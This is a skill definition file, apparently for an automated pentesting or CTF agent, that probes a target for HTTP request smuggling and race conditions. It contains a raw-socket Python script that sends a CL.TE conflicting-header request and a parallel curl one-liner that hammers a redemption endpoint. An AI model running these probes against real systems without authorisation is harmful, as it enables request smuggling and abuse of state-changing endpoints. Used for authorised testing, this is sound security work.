---
id: gap-web-smuggling-race
name: Request smuggling and race checks
description: Check for CL.TE/TE.CL handling and single-packet race conditions.
category: web
triggers: [request smuggling, race condition, cl.te, te.cl]
tools: [python3, curl]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 83
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-single-endpoint-race-conditions-59ebdf]
references: [skill:web-category-overview, skill:challenge-single-endpoint-race-conditions-59ebdf]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Smuggling / race

## Steps

### 1. Check conflicting length/encoding headers

```bash
python3 - <<'PY'
import socket
from urllib.parse import urlparse
url = "{target}"
parsed = urlparse(url if "://" in url else "http://" + url)
host, port = parsed.hostname, parsed.port or (443 if parsed.scheme == "https" else 80)
body = "POST / HTTP/1.1\r\nHost: {}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n".format(host)
try:
    with socket.create_connection((host, port), timeout=8) as sock:
        sock.sendall(body.encode())
        print(sock.recv(4096).decode("latin-1", "replace")[:2000])
except Exception as exc:
    print("failed", exc)
PY
```

### 2. Race a state-changing endpoint

```bash
seq 1 20 | xargs -P20 -I{} curl -sS --max-time 10 -X POST \
  --data 'action=redeem&code=TEST' "{target}" -o /dev/null
```

## Expected

Differential CL/TE responses or multiple successful redemptions.
